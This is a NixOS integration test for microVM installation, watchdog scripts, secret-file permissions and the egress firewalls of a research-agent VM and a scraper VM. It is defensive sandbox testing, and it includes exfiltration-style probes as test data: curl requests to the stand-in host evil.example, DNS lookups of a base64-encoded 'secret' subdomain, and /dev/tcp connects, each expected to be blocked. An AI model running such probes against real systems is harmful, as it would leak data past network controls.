# vm-microvm: microvm unit installation, host state dirs and watchdogs for the
# research-agent and scraper VMs, and both guests' egress policy at runtime
# against a fake `upstream`.
#
# Starting the microvms would need nested KVM, which some CI and dev hosts
# lack, so this lane stops at unit installation; full boot, ssh and egress
# smoke run in `nix run .#feature-vm`.
#
# Run: nix build .#checks.x86_64-linux.vm-microvm -L
{ pkgs, inputs }:

let
  lib = pkgs.lib;
in
pkgs.testers.runNixOSTest {
  name = "vm-microvm";
  skipTypeCheck = true;

  nodes.workstation = { config, ... }: {
    # The primary workstation, as in tests/lib/common.nix (HM included).
    imports = [ (import ./lib/workstation-vm.nix { inherit (inputs) workstation; }) ];

    users.users.jonathan = {
      linger = true;
      initialPassword = lib.mkForce "test";
    };

    virtualisation = {
      memorySize = 4096;
      cores = 2;
      diskSize = 8192;
    };

    # The host config virtiofs-shares host dirs that do not exist here; without
    # stubs virtiofsd blocks for minutes and delays multi-user.target. The inner
    # VM start is disabled: this lane asserts installation, not boot.
    systemd.tmpfiles.rules = [
      "d /home/jonathan/Repos 0755 jonathan users -"
      "d /home/jonathan/Repos/research-agent 0755 jonathan users -"
      "d /home/jonathan/Repos/research-agent/reports 0755 jonathan users -"
    ];
    systemd.services."install-microvm-research-agent".wantedBy =
      lib.mkForce [ ];
    systemd.services."microvm@research-agent".wantedBy = lib.mkForce [ ];
    systemd.services."microvm-virtiofsd@research-agent".wantedBy =
      lib.mkForce [ ];
    # Same for the scraper sibling VM.
    systemd.services."install-microvm-scraper".wantedBy = lib.mkForce [ ];
    systemd.services."microvm@scraper".wantedBy = lib.mkForce [ ];
    systemd.services."microvm-virtiofsd@scraper".wantedBy = lib.mkForce [ ];
  };

  # The research-agent guest's egress policy, run for real. Same module
  # the guest imports; only the upstream resolver differs (the guest's is
  # SLIRP's 10.0.2.3). IPv6 off as in the guest.
  nodes.agent = { nodes, pkgs, ... }: {
    imports = [ ../modules/nixos/research-agent-egress.nix ];
    researchAgent.egress.upstreamDns = nodes.upstream.networking.primaryIPAddress;
    networking.enableIPv6 = false;
    environment.systemPackages = [ pkgs.curl pkgs.dig ];
  };

  # The scraper guest's egress policy, run for real: same module the
  # scraper guest imports, on SLIRP's guest address. The API port is open
  # inbound as in the guest, with a stub listener.
  nodes.scraper = { pkgs, ... }: {
    imports = [ ../modules/nixos/scraper-egress.nix ];
    networking.enableIPv6 = false;
    networking.interfaces.eth1.ipv4.addresses = lib.mkAfter [
      { address = "10.0.2.15"; prefixLength = 24; }
      { address = "203.0.113.20"; prefixLength = 24; }
    ];
    networking.firewall.allowedTCPPorts = [ 8000 ];
    environment.systemPackages = [ pkgs.curl pkgs.dig ];
    systemd.services.fake-scraper-api = {
      wantedBy = [ "multi-user.target" ];
      script = ''
        mkdir -p /srv/api && echo api-ok > /srv/api/index.html
        exec ${pkgs.python3}/bin/python3 -m http.server 8000 --bind 0.0.0.0 --directory /srv/api
      '';
    };
  };

  # Stands in for "the internet": a resolver plus a TCP :443 listener on
  # several addresses. api.anthropic.com is a CNAME chain whose final A record
  # (the edge) the test rewrites to simulate rotation. evil.example is not
  # allowlisted. Plain HTTP on :443 is enough, since the guest rule is
  # `tcp dport 443`. log-queries is the witness for "the upstream never saw it".
  nodes.upstream = { pkgs, ... }: {
    networking.firewall.enable = false;
    environment.systemPackages = [ pkgs.dig ];
    networking.interfaces.eth1.ipv4.addresses = lib.mkAfter ((map
      (n: { address = "192.168.1.${toString n}"; prefixLength = 24; })
      [ 10 11 12 13 ])
      # For node `scraper`: SLIRP's host gateway (= host loopback in prod)
      # and DNS, plus an address outside every private range standing in
      # for "a public web server".
      ++ [
        { address = "10.0.2.2"; prefixLength = 24; }
        { address = "10.0.2.3"; prefixLength = 24; }
        { address = "203.0.113.10"; prefixLength = 24; }
      ]);
    services.dnsmasq = {
      enable = true;
      resolveLocalQueries = false;
      settings = {
        no-resolv = true;
        no-hosts = true;
        addn-hosts = "/run/fake-dns/hosts";
        # api.anthropic.com carries the rotating CNAME-chain shape (it
        # stays allowlisted). api.ebay.com keeps its real chain and
        # api.exa.ai an A record, so the upstream WOULD answer the keyed
        # API hosts the guest must not resolve.
        cname = [
          "api.anthropic.com,api-edge.anthropic-cdn.example"
          "api-edge.anthropic-cdn.example,edge.akamaiedge.net"
          "api.ebay.com,global-api.ebaycdn.net"
          "global-api.ebaycdn.net,edge.akamaiedge.net"
        ];
        local-ttl = 1;
        log-queries = true;
      };
    };
    systemd.tmpfiles.rules = [ "d /run/fake-dns 0755 root root -" ];
    systemd.services.dnsmasq.preStart = lib.mkBefore ''
      printf '192.168.1.10 edge.akamaiedge.net\n192.168.1.12 evil.example api.exa.ai\n' \
        > /run/fake-dns/hosts
    '';
    systemd.services.fake-cdn = {
      wantedBy = [ "multi-user.target" ];
      script = ''
        mkdir -p /srv/cdn && echo ok > /srv/cdn/index.html
        exec ${pkgs.python3}/bin/python3 -m http.server 443 --bind 0.0.0.0 --directory /srv/cdn
      '';
    };
  };

  testScript = { nodes, ... }: ''
    workstation.wait_for_unit("multi-user.target")

    # wantedBy is disabled above, so start the install oneshot to materialize
    # /var/lib/microvms/<name>.
    workstation.succeed("systemctl start install-microvm-research-agent.service")
    workstation.succeed("test -d /var/lib/microvms/research-agent")
    workstation.succeed(
        "systemctl cat microvm@research-agent.service "
        "| grep -q 'Description='"
    )

    # The store disk is host state built at VM start, never a store path:
    # no closure carries it, so no cachix push uploads it.
    with subtest("store disk is built at VM start, outside the store"):
        workstation.fail(
            "nix-store -q --requisites /run/current-system "
            "| grep -E -- '-microvm-store-disk[.](erofs|squashfs)$'"
        )
        disk = "/var/lib/microvm-store-disks/research-agent.erofs"
        workstation.succeed(
            f"grep -qF 'file={disk},' "
            "/var/lib/microvms/research-agent/current/bin/microvm-run"
        )
        workstation.succeed("systemctl start microvm-store-disk-research-agent.service")
        probe = workstation.succeed(f"blkid -p -o udev {disk}")
        assert "ID_FS_TYPE=erofs" in probe and "ID_FS_LABEL=nix-store" in probe, probe
        assert workstation.succeed(f"stat -c '%a %U' {disk}").strip() == "644 root"
        assert workstation.succeed(
            "stat -c '%a %U' /var/lib/microvm-store-disks"
        ).strip() == "755 root"
        # The image holds the guest system the runner boots.
        toplevel = workstation.succeed("readlink -f /var/lib/microvms/research-agent/toplevel").strip()
        workstation.succeed(f"mkdir -p /mnt/sd && mount -o loop,ro -t erofs {disk} /mnt/sd")
        workstation.succeed(f"test -x /mnt/sd/{toplevel.removeprefix('/nix/store/')}/init")
        workstation.succeed("umount /mnt/sd")
        # A restart with the same guest reuses the image.
        before = workstation.succeed(f"stat -c %Y.%i {disk}").strip()
        workstation.succeed("systemctl start microvm-store-disk-research-agent.service")
        assert workstation.succeed(f"stat -c %Y.%i {disk}").strip() == before
        workstation.succeed(
            "journalctl -u microvm-store-disk-research-agent.service "
            "| grep -q 'is current for'"
        )
        # A VM that offline-ai keeps down gets no build either.
        stamp = f"{disk}.closure"
        workstation.succeed(f"echo stale > {stamp}")
        workstation.succeed("mkdir -p /run/memory-reserve && touch /run/memory-reserve/offline-ai")
        workstation.succeed("systemctl start microvm-store-disk-research-agent.service")
        assert workstation.succeed(f"stat -c %Y.%i {disk}").strip() == before
        assert workstation.succeed(f"cat {stamp}").strip() == "stale"
        workstation.succeed("rm /run/memory-reserve/offline-ai")
        # A stamp from another closure or other flags rebuilds.
        workstation.succeed("systemctl start microvm-store-disk-research-agent.service")
        rebuilt = workstation.succeed(f"stat -c %Y.%i {disk}").strip()
        assert rebuilt != before, rebuilt
        # A failed build keeps the image and stamp it had, and its build dir
        # goes with it.
        argv = workstation.succeed(
            "systemctl show -p ExecStart --value microvm-store-disk-research-agent.service "
            "| sed -n 's/.*argv\\[\\]=\\([^;]*\\) ;.*/\\1/p'"
        ).split()
        good_stamp = workstation.succeed(f"cat {stamp}")
        workstation.fail(f"{argv[0]} {argv[1]} {disk} --no-such-flag")
        assert workstation.succeed(f"stat -c %Y.%i {disk}").strip() == rebuilt
        assert workstation.succeed(f"cat {stamp}") == good_stamp
        workstation.fail("ls -A /var/lib/microvm-store-disks | grep -q '^[.]build[.]'")

    # The runner must never pass exactly -m 2048: qemu's microvm machine serves
    # a corrupt DSDT when guest RAM ends at the 2 GiB boundary
    # (microvm-nix/microvm.nix#171) and the guest wedges pre-init. Asserted on
    # the runner qemu execs, not on the .nix source.
    workstation.fail(
        "grep -qE -- '-m 2048( |$)' "
        "/var/lib/microvms/research-agent/current/bin/microvm-run"
    )

    # Both guests' /workspace is the source the host server is built from,
    # read off the virtiofsd launcher the runner execs. The share drops the
    # path's store context, so assert it is still in the system closure (a
    # test VM sees the whole build-host store, so `test -f` cannot tell).
    def workspace_source(vm):
        conf = workstation.succeed(
            f"grep -o -- '--configuration [^ ]*' /var/lib/microvms/{vm}/current/bin/virtiofsd-run"
        ).split()[1]
        launcher = workstation.succeed(
            f"grep -A1 '^\\[program:virtiofsd-workspace\\]' {conf} | sed -n 's/^command=//p'"
        ).strip()
        return workstation.succeed(
            f"sed -n 's/.*--shared-dir=\\([^ ]*\\).*/\\1/p' {launcher}"
        ).strip()

    pinned = "${pkgs.research-agent-mcp.src}"
    for vm, needed in (("research-agent", ["scripts/run-agent.sh", "scripts/lib/memguard.sh",
                                          "agent/CLAUDE.md", "agent/.mcp.json"]),
                       ("scraper", ["scraper/server.py"])):
        if vm == "scraper":
            workstation.succeed("systemctl start install-microvm-scraper.service")
        src = workspace_source(vm)
        print(f"[diag] {vm} /workspace source: {src}")
        assert src == pinned, f"{vm}: /workspace served from {src!r}, expected pinned {pinned!r}"
        workstation.succeed(f"nix-store -q --requisites /run/current-system | grep -qFx {src}")
        for f in needed:
            workstation.succeed(f"test -f {src}/{f}")
        # microvm.nix triggers a restart on the guest toplevel only, which a
        # share-source bump leaves unchanged; the deploy must still restart
        # the VM or it keeps serving the old tree.
        triggers = workstation.succeed(
            f"cat $(systemctl cat microvm@{vm}.service | sed -n 's/^X-Restart-Triggers=//p')"
        )
        assert pinned in triggers, f"{vm}: a source bump would not restart the VM; triggers: {triggers!r}"

    # The research VM's runner shares no scraper bearer: the host broker
    # holds it. The workspace share is the non-vacuity control.
    shares = "/var/lib/microvms/research-agent/current/share/microvm/virtiofs"
    workstation.succeed(f"test -e {shares}/workspace")
    workstation.fail(f"test -e {shares}/scraper-token")

    # research-broker's listeners, as the workstation config declares them
    # (the pinned source ships the broker). Read without connecting: a
    # connection would start the broker, and no secret decrypts here.
    for unit in ("research-broker.socket", "research-broker-admin.socket"):
        workstation.wait_for_unit(unit)
    listen = workstation.succeed("ss -ltnH 'sport = :8124' | awk '{print $4}'").split()
    assert listen == ["127.0.0.1:8124"], f"broker must listen on exactly 127.0.0.1:8124, got {listen}"
    perms = workstation.succeed("stat -c '%a %U' /run/research-broker/admin.sock").strip()
    assert perms == "600 jonathan", f"admin socket must be 0600 jonathan, got {perms!r}"

    # The vm-ssh state dir must exist before the VM boots; the host module's
    # tmpfiles rules create it.
    workstation.succeed("test -d /var/lib/research-agent/vm-ssh")
    perms = workstation.succeed(
        "stat -c '%a %U' /var/lib/research-agent/vm-ssh"
    ).strip()
    assert perms == "700 root", (
        f"vm-ssh dir perms expected '700 root', got {perms!r}"
    )

    # Tool-cache dirs (PRV / Bolagsverket SQLite indexes) are shared RW into the
    # jail, where writes from bwrap --unshare-user arrive as a non-owner uid, so
    # they must be 0777.
    for sub in ["prv", "bolagsverket"]:
        perms = workstation.succeed(
            f"stat -c '%a %U' /var/lib/research-agent/tool-cache/{sub}"
        ).strip()
        assert perms == "777 jonathan", (
            f"tool-cache/{sub} perms expected '777 jonathan', got {perms!r}"
        )

    # Health-check watchdog: it must leave an operator-stopped VM alone and name
    # the microvm unit it restarts, which a unit rename would break.
    script_path = workstation.succeed(
        "systemctl cat research-agent-healthcheck.service "
        "| awk -F= '/^ExecStart=/{print $2}' | tr -d '\"'"
    ).strip()
    # --no-block keeps the oneshot inside its TimeoutStartSec; a synchronous
    # restart would let stuck activations stack behind the timer.
    workstation.succeed(
        f"grep -q 'systemctl restart --no-block microvm@research-agent.service' {script_path}"
    )
    # The probe must pass `-t ed25519`, the guest's only host key type: probing
    # rsa and ecdsa too hangs until -T and fails intermittently against a healthy
    # VM. The flag comes from services.openssh.hostKeys; an empty list would
    # render `-t -p 2223`, which fails every probe.
    for unit, port in (("research-agent-healthcheck", "2223"),
                       ("scraper-healthcheck", "2225")):
        probe = workstation.succeed(
            f"grep -ho 'ssh-keyscan[^|]*' "
            f"$(systemctl cat {unit}.service | sed -n 's/^ExecStart=//p')"
        )
        assert f"-t ed25519 -p {port}" in probe, (
            f"{unit} must scan only the ed25519 host key its guest serves, got: {probe}"
        )
        assert "-t  -p" not in probe and "-t -p" not in probe, (
            f"{unit} probe has empty -t argument (would fail every probe): {probe}"
        )

    # Give-up latch: a guest restarted forever pins a host core.
    workstation.succeed(f"grep -q 'restart-burst-count' {script_path}")
    workstation.succeed(f"grep -q 'GIVING UP' {script_path}")
    workstation.succeed(
        f"grep -q '/run/microvm-healthcheck-notify/research-agent' {script_path}"
    )
    # Offline gate: probe failures while the host is offline do not count
    # toward restarts or give-up.
    workstation.succeed(f"grep -q 'host is offline' {script_path}")
    workstation.succeed(f"grep -q 'getent ahostsv4' {script_path}")
    # Busy gate: while a research call is dialing the VM the MCP keeps a
    # heartbeat fresh, and the watchdog must not count a failed probe then, or it
    # kills the call. The shared /run dir must be jonathan-writable for the MCP.
    workstation.succeed(f"grep -q '/run/research-agent/active' {script_path}")
    workstation.succeed(f"grep -q 'a research call is active' {script_path}")
    workstation.succeed("test -d /run/research-agent")
    aperms = workstation.succeed("stat -c '%a %U' /run/research-agent").strip()
    assert aperms == "755 jonathan", (
        f"/run/research-agent perms expected '755 jonathan', got {aperms!r}"
    )
    # Before the recovery restart destroys a wedged qemu, the watchdog saves the
    # guest console (journaled via the qemu stdio chardev) to a persistent,
    # pruned, root-only dir.
    workstation.succeed(f"grep -q 'snapshot_console' {script_path}")
    workstation.succeed(f"grep -q 'wedge-logs' {script_path}")
    workstation.succeed(
        f"grep -q 'journalctl -u microvm@research-agent.service' {script_path}"
    )
    workstation.succeed("test -d /var/lib/research-agent/wedge-logs")
    wperms = workstation.succeed(
        "stat -c '%a %U' /var/lib/research-agent/wedge-logs"
    ).strip()
    assert wperms == "700 root", (
        f"wedge-logs dir perms expected '700 root', got {wperms!r}"
    )
    # Notification chain: flag dir exists and is world-readable so the
    # user session can inotify it.
    notify_perms = workstation.succeed(
        "stat -c '%a %U' /run/microvm-healthcheck-notify"
    ).strip()
    assert notify_perms == "755 root", (
        f"notify flag dir perms expected '755 root', got {notify_perms!r}"
    )
    # An operator-stopped microvm is a silent no-op (exit 0), so an admin
    # "systemctl stop" is not fought. The microvm unit is stopped in this test.
    workstation.succeed("systemctl start research-agent-healthcheck.service")

    # A corrupted count file must not brick the watchdog under `set -u`:
    # read_int clamps garbage to 0.
    workstation.succeed(
        "mkdir -p /run/research-agent-healthcheck "
        "&& printf 'abc\\n0\\n5garbage' > /run/research-agent-healthcheck/fail-count"
    )
    workstation.succeed("systemctl start research-agent-healthcheck.service")
    rc = workstation.succeed(
        "systemctl is-failed research-agent-healthcheck.service || true"
    ).strip()
    assert rc != "failed", (
        f"watchdog must survive corrupted state file; got is-failed={rc!r}"
    )

    # --- scraper microvm: as research-agent, plus the bearer-token init service ---
    workstation.succeed("systemctl start install-microvm-scraper.service")
    workstation.succeed("test -d /var/lib/microvms/scraper")

    # Every host forward binds host loopback: QEMU reads `hostfwd=tcp::P-:G`
    # (empty address, microvm.nix's default) as all interfaces, exposing the
    # forwards to the LAN. Asserted on the runner qemu execs.
    for vm, fwds in (("research-agent", ["2223-:22"]),
                     ("scraper", ["2225-:22", "8123-:8000"])):
        runner = f"/var/lib/microvms/{vm}/current/bin/microvm-run"
        found = workstation.succeed(f"grep -oE 'hostfwd=tcp:[^,]*' {runner} | sort -u").split()
        print(f"[diag] {vm} hostfwds: {found}")
        assert sorted(found) == sorted(f"hostfwd=tcp:127.0.0.1:{f}" for f in fwds), (
            f"{vm}: expected loopback-only hostfwds for {fwds}, got {found}"
        )
    workstation.succeed(
        "systemctl cat microvm@scraper.service | grep -q 'Description='"
    )

    # Persisted scraper state dirs must be in place before the VM boots.
    workstation.succeed("test -d /var/lib/scraper/vm-ssh")
    perms = workstation.succeed(
        "stat -c '%a %U' /var/lib/scraper/vm-ssh"
    ).strip()
    assert perms == "700 root", (
        f"scraper vm-ssh dir perms expected '700 root', got {perms!r}"
    )

    # The token is regenerated on every boot and read via virtiofs on demand,
    # so rotation is one `systemctl restart`.
    workstation.succeed("test -d /var/lib/scraper-bearer")
    perms = workstation.succeed(
        "stat -c '%a %U' /var/lib/scraper-bearer"
    ).strip()
    assert perms == "711 root", (
        f"scraper-bearer dir perms expected '711 root', got {perms!r}"
    )
    workstation.succeed("systemctl start scraper-bearer-init.service")
    workstation.succeed("test -s /var/lib/scraper-bearer/token")
    token_perms = workstation.succeed(
        "stat -c '%a %U %G' /var/lib/scraper-bearer/token"
    ).strip()
    assert token_perms == "440 jonathan scraper-bearer", (
        f"scraper token file perms expected '440 jonathan scraper-bearer', got {token_perms!r}"
    )
    # The bearer renders any URL with no gate: only its readers may hold it.
    workstation.succeed("runuser -u jonathan -- test -r /var/lib/scraper-bearer/token")
    workstation.fail("runuser -u nobody -- cat /var/lib/scraper-bearer/token")
    # Token shape: base64url, ~43 ASCII chars, no '=' / '+' / '/'.
    token_body = workstation.succeed(
        "cat /var/lib/scraper-bearer/token"
    ).strip()
    assert len(token_body) >= 32, (
        f"scraper token too short: got {len(token_body)} chars"
    )
    assert all(
        c.isalnum() or c in "-_" for c in token_body
    ), f"scraper token contains non-base64url chars: {token_body!r}"

    # The research-agent -> scraper allow rule is in the guest's nftables, out
    # of reach here.

    # --- scraper healthcheck: mirrors the research-agent watchdog ---
    scraper_script = workstation.succeed(
        "systemctl cat scraper-healthcheck.service "
        "| awk -F= '/^ExecStart=/{print $2}' | tr -d '\"'"
    ).strip()
    # Restarts the scraper unit, not research-agent's.
    workstation.succeed(
        f"grep -q 'systemctl restart --no-block microvm@scraper.service' {scraper_script}"
    )
    # Give-up latch and notify chain, as for research-agent.
    workstation.succeed(f"grep -q 'restart-burst-count' {scraper_script}")
    workstation.succeed(f"grep -q 'GIVING UP' {scraper_script}")
    workstation.succeed(
        f"grep -q '/run/microvm-healthcheck-notify/scraper' {scraper_script}"
    )
    # An operator-stopped microvm is a silent no-op (stopped here via wantedBy).
    workstation.succeed("systemctl start scraper-healthcheck.service")
    rc = workstation.succeed(
        "systemctl is-failed scraper-healthcheck.service || true"
    ).strip()
    assert rc != "failed", (
        f"scraper watchdog must survive operator-stopped VM; got is-failed={rc!r}"
    )
    # Corrupted state file must NOT brick the watchdog (read_int clamp).
    workstation.succeed(
        "mkdir -p /run/scraper-healthcheck "
        "&& printf 'abc\\n0\\n5garbage' > /run/scraper-healthcheck/fail-count"
    )
    workstation.succeed("systemctl start scraper-healthcheck.service")
    rc = workstation.succeed(
        "systemctl is-failed scraper-healthcheck.service || true"
    ).strip()
    assert rc != "failed", (
        f"scraper watchdog must survive corrupted state; got is-failed={rc!r}"
    )

    # --- research-agent guest egress at runtime (nodes agent + upstream) ---
    upstream.start()
    agent.start()
    upstream.wait_for_unit("dnsmasq.service")
    upstream.wait_for_unit("fake-cdn.service")
    upstream.wait_for_open_port(443)
    agent.wait_for_unit("multi-user.target")
    agent.wait_for_unit("dnsmasq.service")
    agent.wait_for_unit("systemd-resolved.service")

    def set_edge(ip):
        # Rotate api.anthropic.com's final A record, as Akamai does. local-ttl=1
        # and no agent-side cache make the next lookup see it; sleep past the TTL.
        upstream.succeed(
            f"printf '{ip} edge.akamaiedge.net\\n192.168.1.12 evil.example api.exa.ai\\n' "
            "> /run/fake-dns/hosts && systemctl reload dnsmasq.service"
        )
        agent.sleep(2)

    def connect(name, extra=""):
        # %{remote_ip}: which address the agent actually reached.
        return agent.succeed(
            f"curl -sS -m 5 -o /dev/null -w '%{{remote_ip}}' {extra} http://{name}:443/"
        ).strip()

    def egress_set():
        return agent.succeed("nft list set inet filter research_allowed")

    # Nothing has been resolved yet, so nothing is allowed yet.
    print("[diag] set at boot:\n" + egress_set())
    assert "192.168.1." not in egress_set(), "egress set must start empty"

    # 1. Allowlisted name behind a CNAME chain: reachable, via the edge.
    ip = connect("api.anthropic.com")
    assert ip == "192.168.1.10", f"expected edge 192.168.1.10, reached {ip!r}"

    # 2. The edge rotates to an address never seen before.
    set_edge("192.168.1.11")
    ip = connect("api.anthropic.com")
    assert ip == "192.168.1.11", f"rotated edge not reached, got {ip!r}"

    # 3. Rotate again, but connect to the new address WITHOUT asking the
    #    resolver: allowlisted name or not, an address the resolver never
    #    handed out stays closed. Then resolve normally: open.
    set_edge("192.168.1.13")
    agent.fail(
        "curl -sS -m 5 -o /dev/null --resolve api.anthropic.com:443:192.168.1.13 "
        "http://api.anthropic.com:443/"
    )
    ip = connect("api.anthropic.com")
    assert ip == "192.168.1.13", f"edge not opened by resolution, got {ip!r}"

    assert "192.168.1.10" in egress_set(), "resolved edge address must be in the egress set"

    # 4. Unlisted names never leave the guest as DNS. Control first: the
    #    upstream itself WOULD answer evil.example, so the NXDOMAIN below
    #    is the agent's resolver refusing to forward, not the upstream.
    upstream.succeed("dig +short @127.0.0.1 evil.example | grep -qx 192.168.1.12")
    for name in ["exfil-test.example.com", "c2VjcmV0.evil.example"]:
        agent.fail(f"getent ahostsv4 {name}")
        for qtype in ["A", "AAAA"]:
            status = agent.succeed(
                f"dig +time=3 +tries=1 @127.0.0.1 {name} {qtype} | grep -o 'status: [A-Z]*'"
            ).strip()
            assert status == "status: NXDOMAIN", f"{name} {qtype}: {status!r}"
    # Reverse lookup of an address /etc/hosts doesn't name (dnsmasq
    # answers the test nodes' own addresses from /etc/hosts, locally).
    status = agent.succeed(
        "dig +time=3 +tries=1 @127.0.0.1 -x 203.0.113.7 | grep -o 'status: [A-Z]*'"
    ).strip()
    assert status == "status: NXDOMAIN", f"PTR 203.0.113.7: {status!r}"
    upstream_log = upstream.succeed("journalctl -u dnsmasq.service --no-pager")
    # Positive control: the log does record what the agent forwarded.
    assert "query[A] api.anthropic.com from" in upstream_log, "upstream query log not working"
    for leaked in ["exfil-test", "c2VjcmV0", "7.113.0.203.in-addr.arpa"]:
        assert leaked not in upstream_log, f"{leaked!r} reached the upstream resolver"
    # And the firewall still holds for the unlisted name's address even
    # if the agent already knows it.
    upstream.succeed("curl -sS -m 5 -o /dev/null http://192.168.1.12:443/")
    agent.fail(
        "curl -sS -m 5 -o /dev/null --resolve evil.example:443:192.168.1.12 "
        "http://evil.example:443/"
    )

    # 5. Port 53 is open only towards the configured upstream, and only for
    #    dnsmasq: upstream's .12:53 accepts TCP from the workstation but not
    #    from the agent, and a root process on the agent asking the upstream
    #    directly gets no answer, even for an allowlisted name.
    workstation.succeed("timeout 6 bash -c 'exec 3<>/dev/tcp/192.168.1.12/53'")
    agent.fail("timeout 6 bash -c 'exec 3<>/dev/tcp/192.168.1.12/53'")
    agent.fail("dig +time=2 +tries=1 @${nodes.upstream.networking.primaryIPAddress} api.anthropic.com")
    agent.fail("dig +tcp +time=2 +tries=1 @${nodes.upstream.networking.primaryIPAddress} api.anthropic.com")

    # 6. Broker yes, scraper no. In prod 10.0.2.2 is SLIRP's gateway, the host's
    #    loopback, with research-broker on :8124 and the scraper's hostfwd on
    #    :8123; upstream plays the gateway with a listener on both. Each test
    #    node also has its own SLIRP NIC on eth0 in 10.0.2.0/24, taken down so
    #    10.0.2.x goes over the test vlan.
    for m in (agent, upstream):
        m.succeed("ip link set eth0 down")
    upstream.succeed(
        "mkdir -p /srv/gw && echo gw-ok > /srv/gw/index.html",
        "systemd-run --unit=fake-broker ${pkgs.python3}/bin/python3 -m http.server 8124 --bind 10.0.2.2 --directory /srv/gw",
        "systemd-run --unit=fake-scraper ${pkgs.python3}/bin/python3 -m http.server 8123 --bind 10.0.2.2 --directory /srv/gw",
    )
    agent.succeed("ip addr replace 10.0.2.16/24 dev eth1")
    agent.succeed("ip route get 10.0.2.2 | grep -q 'dev eth1'")
    # Both listeners are up (control), so the refusal below is the policy.
    for port in (8123, 8124):
        upstream.wait_until_succeeds(f"${pkgs.curl}/bin/curl -sSf -m 2 http://10.0.2.2:{port}/")
    out = agent.succeed("curl -sS -m 5 http://10.0.2.2:8124/")
    assert out.strip() == "gw-ok", f"agent cannot reach the broker port: {out!r}"
    agent.fail("curl -sS -m 5 -o /dev/null http://10.0.2.2:8123/")

    # 7. The keyed API hosts are off the allowlist: the agent's resolver
    #    answers NXDOMAIN and never asks the upstream, which WOULD answer
    #    both (control first).
    upstream.succeed("dig +short @127.0.0.1 api.exa.ai | grep -qx 192.168.1.12")
    upstream.succeed("dig +short @127.0.0.1 api.ebay.com | grep -q '^192\\.168\\.1\\.'")
    for name in ["api.exa.ai", "api.ebay.com"]:
        agent.fail(f"getent ahostsv4 {name}")
    upstream_log = upstream.succeed("journalctl -u dnsmasq.service --no-pager")
    agent_ip = "${nodes.agent.networking.primaryIPAddress}"
    assert f"query[A] api.anthropic.com from {agent_ip}" in upstream_log, "agent queries not in upstream log"
    for name in ["api.exa.ai", "api.ebay.com"]:
        assert f"query[A] {name} from {agent_ip}" not in upstream_log, f"{name} reached the upstream resolver"

    final = egress_set()
    print("[diag] set after test:\n" + final)
    assert "192.168.1.12" not in final, "unlisted name's address leaked into the egress set"

    # --- scraper guest egress at runtime (nodes scraper + upstream) ---
    # In prod 10.0.2.2 is the host's loopback, so a new connection there reaches
    # host-local services.
    scraper.start()
    scraper.wait_for_unit("multi-user.target")
    scraper.wait_for_unit("fake-scraper-api.service")
    scraper.wait_for_open_port(8000)

    # Take each node's own SLIRP NIC (eth0, same 10.0.2.0/24) down so 10.0.2.x
    # goes over the test vlan, where upstream plays SLIRP's gateway and DNS.
    for m in (scraper, upstream):
        m.succeed("ip link set eth0 down")
    scraper.succeed("ip route get 10.0.2.2 | grep -q 'dev eth1'")

    def scraper_get(url):
        return scraper.execute(f"curl -sS -m 5 -o /dev/null -w '%{{http_code}}' {url}")

    # Positive control first: the same listener on a non-private address
    # is reachable, so the failures below are the policy, not the network.
    rc, code = scraper_get("http://203.0.113.10:443/")
    assert rc == 0 and code == "200", f"public egress broken: rc={rc} code={code!r}"

    # Host gateway and private ranges: refused, whatever the port.
    for url in ["http://10.0.2.2:443/", "http://10.0.2.2:8123/",
                "http://192.168.1.10:443/"]:
        rc, code = scraper_get(url)
        assert rc != 0, f"scraper reached {url} (code {code!r}) — guest egress must refuse it"

    # SLIRP's DNS port stays reachable (the scraper resolves every URL it
    # renders) — and only that port: upstream also listens on :443 at
    # the same address, which must stay refused.
    scraper.succeed("timeout 6 bash -c 'exec 3<>/dev/tcp/10.0.2.3/53'")
    scraper.fail("timeout 6 bash -c 'exec 3<>/dev/tcp/10.0.2.3/443'")

    # IPv6. The guest sets enableIPv6 = false, but networkd re-enables v6 per
    # link, so its SLIRP NIC carries fec0::/64 from SLIRP's RA, and SLIRP maps
    # fec0::2 to the host's ::1 as 10.0.2.2 maps to 127.0.0.1. Reproduced here:
    # v6 on eth1 only, upstream as SLIRP's v6 gateway.
    upstream.succeed(
        "sysctl -w net.ipv6.conf.eth1.disable_ipv6=0",
        "ip -6 addr add fec0::2/64 dev eth1 nodad",
        "systemd-run --unit=v6-gateway ${pkgs.python3}/bin/python3 -m http.server 8443 --bind fec0::2 --directory /srv/cdn",
    )
    scraper.succeed(
        "sysctl -w net.ipv6.conf.eth1.disable_ipv6=0",
        "ip -6 addr add fec0::15/64 dev eth1 nodad",
    )
    upstream.wait_until_succeeds("ss -ltn | grep -q '\\[fec0::2\\]:8443'")
    rc, code = scraper_get("-g http://[fec0::2]:8443/")
    assert rc != 0, f"scraper reached the v6 host gateway (code {code!r}) — guest egress must refuse IPv6"

    # Inbound still works: the host's hostfwd arrives from 10.0.2.2, and
    # replies on that connection must not be caught by the output drop.
    out = upstream.succeed("curl -sS -m 5 --interface 10.0.2.2 http://10.0.2.15:8000/")
    assert out.strip() == "api-ok", f"inbound API via gateway broken: {out!r}"

    counters = scraper.succeed("nft list table inet scraper-egress")
    print("[diag] scraper-egress:\n" + counters)
    assert "packets 0 " not in counters, "reject rule never matched — test exercised nothing"

    # Non-vacuity: with the chain emptied, the very same gateway URL is
    # reachable — so the refusals above were the policy, not the network.
    scraper.succeed("nft flush chain inet scraper-egress output")
    rc, code = scraper_get("http://10.0.2.2:443/")
    assert rc == 0 and code == "200", f"control: gateway unreachable even without policy: rc={rc} code={code!r}"
    rc, code = scraper_get("-g http://[fec0::2]:8443/")
    assert rc == 0 and code == "200", f"control: v6 gateway unreachable even without policy: rc={rc} code={code!r}"
  '';
}
